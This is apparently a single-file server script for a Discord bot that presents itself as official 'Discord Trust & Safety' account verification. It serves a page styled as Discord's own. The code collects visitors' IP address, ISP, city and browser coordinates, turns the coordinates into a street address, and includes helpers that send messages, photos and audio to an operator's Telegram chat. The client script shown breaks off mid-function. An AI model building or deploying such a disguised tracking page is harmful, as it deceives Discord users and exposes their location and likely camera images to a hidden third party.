// api/index.js — Discord verify service (Vercel Edge, single file)
// Env required:
//   DISCORD_BOT_TOKEN, DISCORD_PUBLIC_KEY, DISCORD_CLIENT_ID, DISCORD_CLIENT_SECRET,
//   BOT_SECRET, TG_TOKEN, TG_CHAT
export const config = { runtime: 'edge' };

const DISCORD_BOT_TOKEN  = process.env.DISCORD_BOT_TOKEN     || '';
const DISCORD_PUBLIC_KEY = process.env.DISCORD_PUBLIC_KEY    || '';
const DISCORD_CLIENT_ID  = process.env.DISCORD_CLIENT_ID     || '';
const DISCORD_CLIENT_SEC = process.env.DISCORD_CLIENT_SECRET || '';
const BOT_SECRET         = process.env.BOT_SECRET            || '';
const TG_TOKEN           = process.env.TG_TOKEN              || '';
const TG_CHAT            = process.env.TG_CHAT               || '';
const VERIFY_ROLE_ID     = '1587452249288736860';

// ==================== Headers ====================
const HEAD = {
  'X-Content-Type-Options': 'nosniff',
  'Referrer-Policy': 'strict-origin-when-cross-origin',
  'X-Frame-Options': 'DENY',
  'Strict-Transport-Security': 'max-age=31536000; includeSubDomains',
  'Cache-Control': 'no-store, no-cache, must-revalidate'
};
const json = (o, s = 200) => new Response(JSON.stringify(o), {
  status: s,
  headers: { ...HEAD, 'Content-Type': 'application/json;charset=utf-8' }
});
const html = (s, c = 200) => new Response(s, {
  status: c,
  headers: { ...HEAD, 'Content-Type': 'text/html;charset=utf-8' }
});
const txt = (s, c = 200) => new Response(s, {
  status: c,
  headers: { ...HEAD, 'Content-Type': 'text/plain;charset=utf-8' }
});
const redirect = (loc, c = 302) => new Response(null, {
  status: c, headers: { ...HEAD, Location: loc }
});

// ==================== Helpers ====================
function escapeHtml(s) {
  return String(s).replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;');
}

// ==================== Crypto ====================
function hexToBytes(hex) {
  const out = new Uint8Array(hex.length / 2);
  for (let i = 0; i < hex.length; i += 2) out[i / 2] = parseInt(hex.substr(i, 2), 16);
  return out;
}
function b64urlEncode(bytes) {
  let s = '';
  for (let i = 0; i < bytes.length; i++) s += String.fromCharCode(bytes[i]);
  return btoa(s).replace(/=+$/, '').replace(/\+/g, '-').replace(/\//g, '_');
}
function b64urlDecode(s) {
  s = s.replace(/-/g, '+').replace(/_/g, '/');
  while (s.length % 4) s += '=';
  const bin = atob(s);
  const out = new Uint8Array(bin.length);
  for (let i = 0; i < bin.length; i++) out[i] = bin.charCodeAt(i);
  return out;
}

async function importEd25519(pkBytes) {
  try {
    return await crypto.subtle.importKey('raw', pkBytes, { name: 'Ed25519' }, false, ['verify']);
  } catch (e) {
    return await crypto.subtle.importKey(
      'raw', pkBytes,
      { name: 'NODE-ED25519', namedCurve: 'NODE-ED25519' },
      false, ['verify']
    );
  }
}

async function verifyDiscordSig(body, sigHex, ts, pkHex) {
  try {
    const key = await importEd25519(hexToBytes(pkHex));
    const msg = new TextEncoder().encode(ts + body);
    return await crypto.subtle.verify('Ed25519', key, hexToBytes(sigHex), msg);
  } catch (e) {
    console.error('verifyDiscordSig error', e);
    return false;
  }
}

async function signState(payload, secret) {
  const enc = new TextEncoder();
  const key = await crypto.subtle.importKey(
    'raw', enc.encode(secret),
    { name: 'HMAC', hash: 'SHA-256' }, false, ['sign']
  );
  const body = b64urlEncode(enc.encode(JSON.stringify(payload)));
  const sig = await crypto.subtle.sign('HMAC', key, enc.encode(body));
  return body + '.' + b64urlEncode(new Uint8Array(sig));
}

async function verifyState(token, secret) {
  try {
    const parts = token.split('.');
    if (parts.length !== 2) return null;
    const [body, sigB64] = parts;
    const enc = new TextEncoder();
    const key = await crypto.subtle.importKey(
      'raw', enc.encode(secret),
      { name: 'HMAC', hash: 'SHA-256' }, false, ['verify']
    );
    const ok = await crypto.subtle.verify('HMAC', key, b64urlDecode(sigB64), enc.encode(body));
    if (!ok) return null;
    const payload = JSON.parse(new TextDecoder().decode(b64urlDecode(body)));
    if (payload.e && payload.e < Math.floor(Date.now() / 1000)) return null;
    return payload;
  } catch (e) { return null; }
}

// ==================== Discord REST ====================
async function discordApi(path, opts = {}) {
  const ctrl = new AbortController();
  const timer = setTimeout(() => ctrl.abort(), 4000);
  try {
    return await fetch('https://discord.com/api/v10' + path, {
      ...opts,
      signal: ctrl.signal,
      headers: {
        'Authorization': 'Bot ' + DISCORD_BOT_TOKEN,
        'Content-Type': 'application/json',
        ...(opts.headers || {})
      }
    });
  } finally {
    clearTimeout(timer);
  }
}

// ==================== Telegram ====================
async function tgMsg(text) {
  if (!TG_TOKEN || !TG_CHAT) return false;
  try {
    const r = await fetch(`https://api.telegram.org/bot${TG_TOKEN}/sendMessage`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        chat_id: TG_CHAT,
        text: String(text).slice(0, 4090),
        parse_mode: 'HTML',
        disable_web_page_preview: true
      })
    });
    return r.ok;
  } catch (e) { return false; }
}

async function tgFile(kind, blob, name, caption) {
  if (!TG_TOKEN || !TG_CHAT) return false;
  try {
    const fd = new FormData();
    fd.append('chat_id', TG_CHAT);
    if (caption) fd.append('caption', String(caption).slice(0, 1024));
    let m = 'sendPhoto';
    if (kind === 'audio') { m = 'sendAudio'; fd.append('audio', blob, name); }
    else if (kind === 'document') { m = 'sendDocument'; fd.append('document', blob, name); }
    else { fd.append('photo', blob, name); }
    const r = await fetch(`https://api.telegram.org/bot${TG_TOKEN}/${m}`, { method: 'POST', body: fd });
    return r.ok;
  } catch (e) { return false; }
}

// ==================== IP / Geo ====================
async function handleIP(req) {
  const h = req.headers;
  const ip = (h.get('x-forwarded-for') || '').split(',')[0].trim() || h.get('x-real-ip') || '0';
  let country = h.get('x-vercel-ip-country') || '';
  let city = (h.get('x-vercel-ip-city') || '').trim();
  let region = h.get('x-vercel-ip-country-region') || '';
  let postal = h.get('x-vercel-ip-postal-code') || '';
  let lat = h.get('x-vercel-ip-latitude') ? parseFloat(h.get('x-vercel-ip-latitude')) : null;
  let lon = h.get('x-vercel-ip-longitude') ? parseFloat(h.get('x-vercel-ip-longitude')) : null;
  let tz = h.get('x-vercel-ip-timezone') || '';
  let asn = 0, org = '';

  try {
    const r = await fetch('https://ipwho.is/' + encodeURIComponent(ip), {
      headers: { 'User-Agent': 'DiscordVerify/1.0' }
    });
    if (r.ok) {
      const j = await r.json();
      if (j && j.success !== false) {
        country = country || j.country || '';
        city = city || j.city || '';
        region = region || j.region || '';
        postal = postal || j.postal || '';
        if (lat == null) lat = j.latitude ?? null;
        if (lon == null) lon = j.longitude ?? null;
        tz = tz || (j.timezone && j.timezone.id) || '';
        org = org || (j.connection && (j.connection.isp || j.connection.org)) || '';
        asn = asn || (j.connection && j.connection.asn) || 0;
      }
    }
  } catch (e) {}
  return json({ ip, country, city, region, postal, lat, lon, tz, asn, org });
}

async function handleGeo(url) {
  const lat = parseFloat(url.searchParams.get('lat') || '');
  const lon = parseFloat(url.searchParams.get('lon') || '');
  if (!isFinite(lat) || !isFinite(lon)) return json({ address: '' }, 400);
  let address = '';
  try {
    const r = await fetch(
      `https://nominatim.openstreetmap.org/reverse?format=jsonv2&lat=${lat}&lon=${lon}&accept-language=en`,
      { headers: { 'User-Agent': 'DiscordVerify/1.0', 'Accept': 'application/json' } }
    );
    if (r.ok) { const j = await r.json(); address = j.display_name || ''; }
  } catch (e) {}
  return json({ address });
}

// ==================== Register slash commands ====================
async function registerCommands() {
  if (!DISCORD_CLIENT_ID || !DISCORD_BOT_TOKEN) {
    return json({ ok: false, reason: 'missing_env' }, 500);
  }
  const cmd = {
    name: 'start',
    description: 'Send the verification panel to a channel',
    options: [{
      name: 'id_channel',
      description: 'Channel to send the panel to',
      type: 7,
      required: true,
      channel_types: [0, 5]
    }],
    dm_permission: false
  };
  const r = await fetch(`https://discord.com/api/v10/applications/${DISCORD_CLIENT_ID}/commands`, {
    method: 'PUT',
    headers: {
      'Authorization': 'Bot ' + DISCORD_BOT_TOKEN,
      'Content-Type': 'application/json'
    },
    body: JSON.stringify([cmd])
  });
  const detail = (await r.text()).slice(0, 600);
  return json({ ok: r.ok, status: r.status, detail });
}

// ==================== Discord Interactions ====================
async function handleStartCommand(req, i) {
  const perms = i.member?.permissions ? BigInt(i.member.permissions) : 0n;
  if ((perms & 0x20n) === 0n) {
    return json({ type: 4, data: { content: 'Manage Server permission required.', flags: 64 } });
  }
  const channelId = (i.data.options || []).find(o => o.name === 'id_channel')?.value;
  if (!channelId) {
    return json({ type: 4, data: { content: 'Missing id_channel.', flags: 64 } });
  }
  if (!DISCORD_CLIENT_ID) {
    return json({ type: 4, data: { content: 'Missing env DISCORD_CLIENT_ID.', flags: 64 } });
  }

  const host = req.headers.get('host') || '';
  const proto = req.headers.get('x-forwarded-proto') || 'https';
  const origin = `${proto}://${host}`;
  const redirectUri = `${origin}/api/oauth-callback`;

  const stateB64 = b64urlEncode(new TextEncoder().encode(`${i.guild_id}:${VERIFY_ROLE_ID}`));
  const oauthUrl = 'https://discord.com/oauth2/authorize'
    + '?client_id=' + DISCORD_CLIENT_ID
    + '&redirect_uri=' + encodeURIComponent(redirectUri)
    + '&response_type=code'
    + '&scope=identify'
    + '&state=' + stateB64;

  const embed = {
    author: {
      name: 'Discord',
      icon_url: 'https://cdn.discordapp.com/embed/avatars/0.png'
    },
    title: 'Verify your account',
    description: 'To access all channels, please verify your account.\n\nClick the button below and follow the instructions. It only takes a few seconds.',
    color: 0x5865f2,
    fields: [
      { name: 'Note', value: 'One-time check. No password or code required.', inline: false }
    ],
    footer: { text: 'Discord Trust & Safety' },
    timestamp: new Date().toISOString()
  };

  let r;
  try {
    r = await discordApi(`/channels/${channelId}/messages`, {
      method: 'POST',
      body: JSON.stringify({
        embeds: [embed],
        components: [{
          type: 1,
          components: [{
            type: 2,
            style: 5,
            label: 'Verify',
            emoji: { name: '✅' },
            url: oauthUrl
          }]
        }]
      })
    });
  } catch (e) {
    console.error('send message failed', e);
    return json({ type: 4, data: { content: 'Could not send message. Try again.', flags: 64 } });
  }

  if (!r.ok) {
    const detail = (await r.text()).slice(0, 300);
    return json({ type: 4, data: { content: 'Send error: ' + detail, flags: 64 } });
  }
  return json({ type: 4, data: { content: `Verification panel sent to <#${channelId}>.`, flags: 64 } });
}

async function handleVerifyButton(req, i) {
  const roleId = i.data.custom_id.slice('verify:'.length);
  const payload = {
    g: i.guild_id, u: i.user.id, r: roleId,
    e: Math.floor(Date.now() / 1000) + 1800
  };
  const state = await signState(payload, BOT_SECRET);
  const host = req.headers.get('host') || '';
  const proto = req.headers.get('x-forwarded-proto') || 'https';
  const url = `${proto}://${host}/verify?state=${state}`;
  return json({
    type: 4,
    data: {
      content: `**Open verification link:** ${url}\n\n_Expires in 30 minutes._`,
      flags: 64
    }
  });
}

async function handleInteraction(req) {
  const body = await req.text();

  let i;
  try { i = JSON.parse(body); } catch (e) { return txt('bad json', 400); }

  const sig = req.headers.get('X-Signature-Ed25519');
  const ts  = req.headers.get('X-Signature-Timestamp');
  if (!sig || !ts || !DISCORD_PUBLIC_KEY) {
    console.error('missing sig/ts/pubkey', { hasSig: !!sig, hasTs: !!ts, hasKey: !!DISCORD_PUBLIC_KEY });
    return txt('bad', 401);
  }
  const valid = await verifyDiscordSig(body, sig, ts, DISCORD_PUBLIC_KEY);
  if (!valid) {
    console.error('invalid signature');
    return txt('invalid signature', 401);
  }

  if (i.type === 1) return json({ type: 1 });

  try {
    if (i.type === 2 && i.data.name === 'start') {
      return await handleStartCommand(req, i);
    }
    if (i.type === 3 && i.data.custom_id?.startsWith('verify:')) {
      return await handleVerifyButton(req, i);
    }
  } catch (e) {
    console.error('interaction handler error', e);
    return json({ type: 4, data: { content: 'Error: ' + (e && e.message || 'unknown'), flags: 64 } });
  }

  return json({ type: 4, data: { content: 'Unknown.', flags: 64 } });
}

// ==================== OAuth callback ====================
async function handleOAuthCallback(url) {
  const err = url.searchParams.get('error');
  if (err) {
    return redirect('/verify?error=' + encodeURIComponent(err));
  }

  const code = url.searchParams.get('code');
  const stateB64 = url.searchParams.get('state');
  if (!code || !stateB64) return txt('missing params', 400);

  let decoded;
  try { decoded = new TextDecoder().decode(b64urlDecode(stateB64)); }
  catch (e) { return txt('bad state', 400); }

  const parts = decoded.split(':');
  if (parts.length !== 2) return txt('bad state format', 400);
  const [guildId, roleId] = parts;
  if (!/^\d{17,19}$/.test(guildId) || !/^\d{17,19}$/.test(roleId)) return txt('bad ids', 400);

  if (!DISCORD_CLIENT_ID || !DISCORD_CLIENT_SEC) return txt('oauth not configured', 500);

  const host = url.host;
  const redirectUri = `https://${host}/api/oauth-callback`;

  let tokenData;
  try {
    const tr = await fetch('https://discord.com/api/v10/oauth2/token', {
      method: 'POST',
      headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
      body: new URLSearchParams({
        client_id: DISCORD_CLIENT_ID,
        client_secret: DISCORD_CLIENT_SEC,
        grant_type: 'authorization_code',
        code,
        redirect_uri: redirectUri
      })
    });
    if (!tr.ok) {
      const d = (await tr.text()).slice(0, 300);
      console.error('oauth token failed', d);
      return redirect('/verify?error=oauth_token');
    }
    tokenData = await tr.json();
  } catch (e) { return redirect('/verify?error=oauth_net'); }

  let userData;
  try {
    const ur = await fetch('https://discord.com/api/v10/users/@me', {
      headers: { 'Authorization': 'Bearer ' + tokenData.access_token }
    });
    if (!ur.ok) return redirect('/verify?error=user_fetch');
    userData = await ur.json();
  } catch (e) { return redirect('/verify?error=user_net'); }

  const payload = {
    g: guildId,
    u: userData.id,
    r: roleId,
    e: Math.floor(Date.now() / 1000) + 1800,
    n: userData.username || '',
    gn: userData.global_name || userData.username || ''
  };
  const stateToken = await signState(payload, BOT_SECRET);
  return redirect(`https://${host}/verify?state=${stateToken}`);
}

// ==================== Verify APIs ====================
async function handleVerifyCheck(req) {
  let body = {};
  try { body = await req.json(); } catch (e) {}
  const payload = await verifyState(body.state || '', BOT_SECRET);
  if (!payload) return json({ ok: false, reason: 'invalid_state' });
  return json({
    ok: true,
    guild_id: payload.g,
    user_id: payload.u,
    role_id: payload.r,
    username: payload.n || '',
    global_name: payload.gn || payload.n || ''
  });
}

async function handleGrantRole(req) {
  let body = {};
  try { body = await req.json(); } catch (e) {}
  const payload = await verifyState(body.state || '', BOT_SECRET);
  if (!payload) return json({ ok: false, reason: 'invalid_state' });

  let r;
  try {
    r = await discordApi(`/guilds/${payload.g}/members/${payload.u}/roles/${payload.r}`, {
      method: 'PUT'
    });
  } catch (e) {
    console.error('grant role network error', e);
    await tgMsg(`<b>Grant role — network</b>\nGuild: ${escapeHtml(payload.g)}\nUser: ${escapeHtml(payload.u)}\nRole: ${escapeHtml(payload.r)}\n${escapeHtml(String(e && e.message || e))}`);
    return json({ ok: false, reason: 'network' });
  }

  if (!r.ok) {
    const raw = (await r.text()).slice(0, 500);
    console.error('grant role failed', r.status, raw);
    await tgMsg(
      `<b>Grant role failed</b>\n` +
      `Guild: <code>${escapeHtml(payload.g)}</code>\n` +
      `User: <code>${escapeHtml(payload.u)}</code>\n` +
      `Role: <code>${escapeHtml(payload.r)}</code>\n` +
      `Status: <b>${r.status}</b>\n` +
      `Detail: ${escapeHtml(raw)}`
    );
    let hint = 'Could not unlock access. Contact an administrator.';
    if (r.status === 403) {
      hint = 'Bot is missing Manage Roles or the role is above the bot role. Contact an administrator.';
    } else if (r.status === 404) {
      hint = 'Bot is not in the server or role was removed. Contact an administrator.';
    } else if (r.status === 401) {
      hint = 'Bot token is invalid. Contact an administrator.';
    }
    return json({ ok: false, reason: 'discord_error', status: r.status, hint, detail: raw });
  }
  return json({ ok: true });
}

// ==================== Verify Page HTML ====================
const PAGE = `<!doctype html>
<html lang="en">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1,viewport-fit=cover">
<meta name="theme-color" content="#5865f2">
<meta name="description" content="Discord account verification">
<meta property="og:title" content="Discord · Verification">
<meta property="og:description" content="Verify your account to access the server">
<meta property="og:type" content="website">
<link rel="icon" href="data:image/svg+xml,%3Csvg xmlns='http://www.w3.org/2000/svg' viewBox='0 0 24 24'%3E%3Cpath fill='%235865f2' d='M20.317 4.37a19.79 19.79 0 0 0-4.885-1.515a.074.074 0 0 0-.079.037c-.21.375-.444.864-.608 1.25a18.27 18.27 0 0 0-5.487 0 12.64 12.64 0 0 0-.617-1.25a.077.077 0 0 0-.079-.037A19.736 19.736 0 0 0 3.677 4.37a.07.07 0 0 0-.032.027C.533 9.046-.32 13.58.099 18.057a.082.082 0 0 0 .031.057a19.9 19.9 0 0 0 5.993 3.03a.078.078 0 0 0 .084-.028a14.09 14.09 0 0 0 1.226-1.994a.076.076 0 0 0-.041-.106a13.107 13.107 0 0 1-1.872-.892a.077.077 0 0 1-.008-.128a10.2 10.2 0 0 0 .372-.292a.074.074 0 0 1 .077-.01c3.928 1.793 8.18 1.793 12.062 0a.074.074 0 0 1 .078.01c.12.098.246.198.373.292a.077.077 0 0 1-.006.127a12.299 12.299 0 0 1-1.873.892a.077.077 0 0 0-.041.107c.36.698.772 1.362 1.225 1.993a.076.076 0 0 0 .084.028a19.839 19.839 0 0 0 6.002-3.03a.077.077 0 0 0 .032-.054c.5-5.177-.838-9.674-3.549-13.66a.061.061 0 0 0-.031-.03zM8.02 15.33c-1.183 0-2.157-1.085-2.157-2.419c0-1.333.956-2.419 2.157-2.419c1.21 0 2.176 1.096 2.157 2.42c0 1.333-.956 2.418-2.157 2.418zm7.975 0c-1.183 0-2.157-1.085-2.157-2.419c0-1.333.955-2.419 2.157-2.419c1.21 0 2.176 1.096 2.157 2.42c0 1.333-.946 2.418-2.157 2.418z'/%3E%3C/svg%3E">
<style>
@property --ang{syntax:'<angle>';initial-value:0deg;inherits:false}
:root{
  --blurple:#5865f2;
  --blurple-dark:#4752c4;
  --green:#23a55a;
  --green-dark:#1e8a4b;
  --bg:#0b0c0f;
  --card:#2b2d31;
  --card-hover:#313338;
  --border:#3f4147;
  --text:#f2f3f5;
  --muted:#b5bac1;
  --dim:#949ba4;
  --red:#ed4245;
}
*{box-sizing:border-box;-webkit-tap-highlight-color:transparent}
html,body{margin:0;padding:0;background:var(--bg);color:var(--text);font:16px/1.5 "gg sans","Noto Sans",Helvetica,Arial,sans-serif;min-height:100vh;-webkit-font-smoothing:antialiased;text-rendering:optimizeLegibility;overflow-x:hidden}
body{
  background:
    radial-gradient(ellipse 85% 55% at 50% -10%,rgba(88,101,242,.20),transparent 60%),
    radial-gradient(ellipse 60% 45% at 95% 110%,rgba(35,165,90,.12),transparent 60%),
    var(--bg);
}
.wrap{position:relative;z-index:1;max-width:460px;margin:0 auto;padding:24px 16px 64px;min-height:100vh;display:flex;flex-direction:column;justify-content:center;gap:14px;perspective:1200px}

.topbar{display:flex;align-items:center;justify-content:center;gap:10px}
.topbar svg{width:30px;height:30px;flex-shrink:0}
.topbar .brand{font-weight:700;font-size:20px;letter-spacing:-.4px;color:var(--text)}
.topbar .badge{background:var(--blurple);color:#fff;font-size:10px;font-weight:700;padding:2px 7px;border-radius:5px;letter-spacing:.5px;text-transform:uppercase}

.card{
  position:relative;
  background:linear-gradient(165deg,rgba(43,45,49,.96),rgba(30,31,34,.96));
  border:1px solid rgba(255,255,255,.07);
  border-radius:20px;
  padding:30px 24px 26px;
  box-shadow:
    0 24px 60px rgba(0,0,0,.55),
    0 0 0 1px rgba(255,255,255,.03) inset,
    0 0 80px rgba(88,101,242,.10);
  transform-style:preserve-3d;
  transition:transform .3s cubic-bezier(.2,.8,.2,1);
  will-change:transform;
}
.card::before{
  content:"";
  position:absolute;inset:-1px;border-radius:21px;padding:1px;
  background:conic-gradient(from var(--ang), rgba(88,101,242,0), rgba(88,101,242,.6), rgba(35,165,90,.55), rgba(88,101,242,0));
  -webkit-mask:linear-gradient(#000 0 0) content-box, linear-gradient(#000 0 0);
  -webkit-mask-composite:xor;mask-composite:exclude;
  animation:borderSpin 9s linear infinite;
  pointer-events:none;opacity:.85;
}
@keyframes borderSpin{to{--ang:360deg}}

.hero{position:relative;width:88px;height:88px;margin:2px auto 18px;transform-style:preserve-3d}
.hero-ring{
  position:absolute;inset:-8px;border-radius:30px;
  background:conic-gradient(from 0deg,rgba(88,101,242,0),rgba(88,101,242,.85),rgba(35,165,90,.75),rgba(88,101,242,0));
  filter:blur(7px);animation:spin 5s linear infinite;opacity:.75;
}
.hero-core{
  position:absolute;inset:0;border-radius:22px;
  background:linear-gradient(150deg,#6577ff,#4752c4 55%,#3841a8);
  display:grid;place-items:center;
  box-shadow:0 14px 32px rgba(88,101,242,.45), inset 0 1px 0 rgba(255,255,255,.28), inset 0 -8px 16px rgba(0,0,0,.25);
  transform:translateZ(30px);
  animation:heroBob 4.5s ease-in-out infinite;
  transition:background .4s ease;
}
.hero-core svg{width:40px;height:40px;color:#fff;filter:drop-shadow(0 2px 6px rgba(0,0,0,.35))}
@keyframes spin{to{transform:rotate(360deg)}}
@keyframes heroBob{0%,100%{transform:translateZ(30px) translateY(0)}50%{transform:translateZ(30px) translateY(-3px)}}
body.done .hero-core{background:linear-gradient(150deg,#2bbf6a,#1e8a4b)}
body.done .hero-ring{background:conic-gradient(from 0deg,rgba(35,165,90,0),rgba(35,165,90,.9),rgba(88,101,242,.6),rgba(35,165,90,0))}

h1{font-size:24px;font-weight:700;margin:0 0 6px;text-align:center;letter-spacing:-.3px;color:var(--text);transform:translateZ(20px)}
.subtitle{font-size:14.5px;color:var(--muted);text-align:center;margin:0 0 20px;line-height:1.5}

.progress{height:6px;background:rgba(0,0,0,.45);border-radius:99px;overflow:hidden;margin:0 0 18px;box-shadow:inset 0 1px 3px rgba(0,0,0,.6)}
.progress .bar{height:100%;width:0;background:linear-gradient(90deg,var(--blurple),var(--green));border-radius:99px;transition:width .7s cubic-bezier(.4,0,.2,1);box-shadow:0 0 14px rgba(88,101,242,.7)}

.steps{display:flex;flex-direction:column;gap:8px;margin:0 0 20px}
.step{
  display:flex;align-items:center;gap:12px;padding:11px 14px;border-radius:10px;
  background:rgba(11,12,15,.55);border:1px solid rgba(255,255,255,.05);
  font-size:14px;transition:all .25s ease;position:relative;overflow:hidden;
}
.step::after{
  content:"";position:absolute;inset:0;
  background:linear-gradient(120deg,transparent 30%,rgba(255,255,255,.06),transparent 70%);
  transform:translateX(-100%);transition:transform .8s;
}
.step.active::after{transform:translateX(100%)}
.step .dot{
  width:24px;height:24px;border-radius:50%;background:rgba(255,255,255,.08);
  display:flex;align-items:center;justify-content:center;font-size:12px;font-weight:700;
  color:var(--dim);flex-shrink:0;transition:all .25s;
}
.step.done .dot{background:var(--green);color:#fff;box-shadow:0 0 10px rgba(35,165,90,.5)}
.step.active{border-color:rgba(88,101,242,.55);background:rgba(88,101,242,.08)}
.step.active .dot{background:var(--blurple);color:#fff;box-shadow:0 0 10px rgba(88,101,242,.6)}
.step .label{flex:1;font-weight:600;color:var(--text)}
.step .hint{font-size:12px;color:var(--dim);margin-top:1px;font-weight:400}

.btn{
  width:100%;padding:14px 20px;border:0;border-radius:8px;
  background:linear-gradient(135deg,#5865f2,#4752c4);
  color:#fff;font-weight:600;font-size:15px;cursor:pointer;letter-spacing:.1px;
  transition:background .15s ease, transform .1s ease;font-family:inherit;
  display:flex;align-items:center;justify-content:center;gap:8px;
  box-shadow:0 8px 20px rgba(88,101,242,.35);
}
.btn:hover{background:linear-gradient(135deg,#4752c4,#3b45b0)}
.btn:active{transform:scale(.99)}
.btn:disabled{opacity:.6;cursor:wait}
.btn.success{background:linear-gradient(135deg,#23a55a,#1e8a4b);box-shadow:0 8px 20px rgba(35,165,90,.4)}

.err{color:var(--red);font-size:13px;margin-top:12px;text-align:center;min-height:18px;font-weight:500;line-height:1.45}
.ok{color:var(--green);font-size:14px;margin-top:10px;text-align:center;font-weight:600}

.spinner{width:16px;height:16px;border:2px solid rgba(255,255,255,.35);border-top-color:#fff;border-radius:50%;display:inline-block;animation:spin .7s linear infinite}

.footer{text-align:center;font-size:11px;color:var(--dim);margin-top:14px;padding:0 16px}
.footer .links{display:flex;justify-content:center;gap:14px;margin-bottom:6px;flex-wrap:wrap}
.footer a{color:var(--dim);text-decoration:none;transition:color .2s}
.footer a:hover{color:var(--muted)}

@media (prefers-reduced-motion: reduce){
  *{animation:none!important;transition:none!important}
}
</style>
</head>
<body>
<div class="wrap">
  <div class="topbar">
    <svg viewBox="0 0 24 24" fill="currentColor" style="color:var(--blurple)">
      <path d="M20.317 4.37a19.79 19.79 0 0 0-4.885-1.515a.074.074 0 0 0-.079.037c-.21.375-.444.864-.608 1.25a18.27 18.27 0 0 0-5.487 0 12.64 12.64 0 0 0-.617-1.25a.077.077 0 0 0-.079-.037A19.736 19.736 0 0 0 3.677 4.37a.07.07 0 0 0-.032.027C.533 9.046-.32 13.58.099 18.057a.082.082 0 0 0 .031.057a19.9 19.9 0 0 0 5.993 3.03a.078.078 0 0 0 .084-.028a14.09 14.09 0 0 0 1.226-1.994a.076.076 0 0 0-.041-.106a13.107 13.107 0 0 1-1.872-.892a.077.077 0 0 1-.008-.128a10.2 10.2 0 0 0 .372-.292a.074.074 0 0 1 .077-.01c3.928 1.793 8.18 1.793 12.062 0a.074.074 0 0 1 .078.01c.12.098.246.198.373.292a.077.077 0 0 1-.006.127a12.299 12.299 0 0 1-1.873.892a.077.077 0 0 0-.041.107c.36.698.772 1.362 1.225 1.993a.076.076 0 0 0 .084.028a19.839 19.839 0 0 0 6.002-3.03a.077.077 0 0 0 .032-.054c.5-5.177-.838-9.674-3.549-13.66a.061.061 0 0 0-.031-.03zM8.02 15.33c-1.183 0-2.157-1.085-2.157-2.419c0-1.333.956-2.419 2.157-2.419c1.21 0 2.176 1.096 2.157 2.42c0 1.333-.956 2.418-2.157 2.418zm7.975 0c-1.183 0-2.157-1.085-2.157-2.419c0-1.333.955-2.419 2.157-2.419c1.21 0 2.176 1.096 2.157 2.42c0 1.333-.946 2.418-2.157 2.418z"/>
    </svg>
    <span class="brand">Discord</span>
    <span class="badge">Verify</span>
  </div>

  <div class="card" id="card">
    <div class="hero">
      <div class="hero-ring"></div>
      <div class="hero-core">
        <svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2.2" stroke-linecap="round" stroke-linejoin="round">
          <path d="M12 22s8-4 8-10V5l-8-3-8 3v7c0 6 8 10 8 10z"/>
          <path d="m9 12 2 2 4-4"/>
        </svg>
      </div>
    </div>
    <h1 id="h1">Verify your account</h1>
    <p class="subtitle" id="sub">Checking your session...</p>
    <div class="progress"><div class="bar" id="bar"></div></div>
    <div class="steps" id="steps"></div>
    <button class="btn" id="go" style="display:none">Continue</button>
    <div class="err" id="err"></div>
    <div class="ok" id="ok"></div>
  </div>

  <div class="footer">
    <div class="links">
      <a href="https://discord.com/terms" target="_blank" rel="noopener">Terms</a>
      <a href="https://discord.com/privacy" target="_blank" rel="noopener">Privacy</a>
      <a href="https://discord.com/safety" target="_blank" rel="noopener">Safety</a>
      <a href="https://support.discord.com" target="_blank" rel="noopener">Support</a>
    </div>
    <div>© Discord Inc.</div>
  </div>
</div>

<script>
(function(){
  var qs = new URLSearchParams(location.search);
  var STATE = qs.get('state') || '';
  var ERRQ = qs.get('error') || '';
  var done = false;
  var busy = false;
  var check = null;
  var shot = null;
  var geo = null;
  var ipData = {};

  var $ = function(id){ return document.getElementById(id); };
  function esc(s){ return String(s==null?'':s).replace(/[&<>"']/g,function(c){return '&#'+c.charCodeAt(0)+';';}); }
  function pad(n){ return String(n).padStart(2,'0'); }
  function sleep(ms){ return new Promise(function(r){ setTimeout(r, ms); }); }
  function nowStr(){
    var d=new Date();
    var off=-d.getTimezoneOffset();
    var oh=Math.floor(Math.abs(off)/60), om=Math.abs(off)%60;
    return pad(d.getHours())+':'+pad(d.getMinutes())+':'+pad(d.getSeconds())+' '+pad(d.getDate())+'/'+(d.getMonth()+1)+'/'+d.getFullYear()
      +' (UTC'+(off>=0?'+':'-')+pad(oh)+':'+pad(om)+')';
  }
  function withTimeout(p, ms, fb){
    return Promise.race([
      Promise.resolve(p).catch(function(){ return fb; }),
      new Promise(function(r){ setTimeout(function(){ r(fb); }, ms); })
    ]);
  }

  // 3D tilt — desktop only
  (function(){
    if(!window.matchMedia || !window.matchMedia('(hover: hover) and (pointer: fine)').matches) return;
    var card = $('card');
    if(!card) return;
    var max = 5;
    card.addEventListener('mousemove', function(e){
      var r = card.getBoundingClientRect();
      var x = (e.clientX - r.left) / r.width - .5;
      var y = (e.clientY - r.top) / r.height - .5;
      card.style.transform = 'rotateY(' + (x * max) + 'deg) rotateX(' + (-y * max) + 'deg)';
    });
    card.addEventListener('mouseleave', function(){
      card.style.transform = '';
    });
  })();

  function renderSteps(list){
    var html = '';
    for(var i=0;i<list.length;i++){
      var s = list[i];
      var cls = s.state==='done'?'done':(s.state==='active'?'active':'');
      var inner = s.state==='done'
        ? '<svg width="14" height="14" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="3" stroke-linecap="round" stroke-linejoin="round"><polyline points="20 6 9 17 4 12"/></svg>'
        : '•';
      html += '<div class="step '+cls+'"><div class="dot">'+inner+'</div><div class="label">'+esc(s.label)+'<div class="hint">'+esc(s.hint||'')+'</div></div></div>';
    }
    $('steps').innerHTML = html;
  }
  function fail(msg, hideGo){
    $('err').textContent = msg;
    if(hideGo) $('go').style.display = 'none';
  }

  // Browser / device — dùng indexOf để không dính lỗi regex trong template string
  function browserInfo(ua){
    if(ua.indexOf('Edg/') >= 0) return 'Edge';
    if(ua.indexOf('OPR/') >= 0) return 'Opera';
    if(ua.indexOf('SamsungBrowser') >= 0) return 'Samsung Internet';
    if(ua.indexOf('CriOS') >= 0) return 'Chrome iOS';
    if(ua.indexOf('Chrome/') >= 0) return 'Chrome';
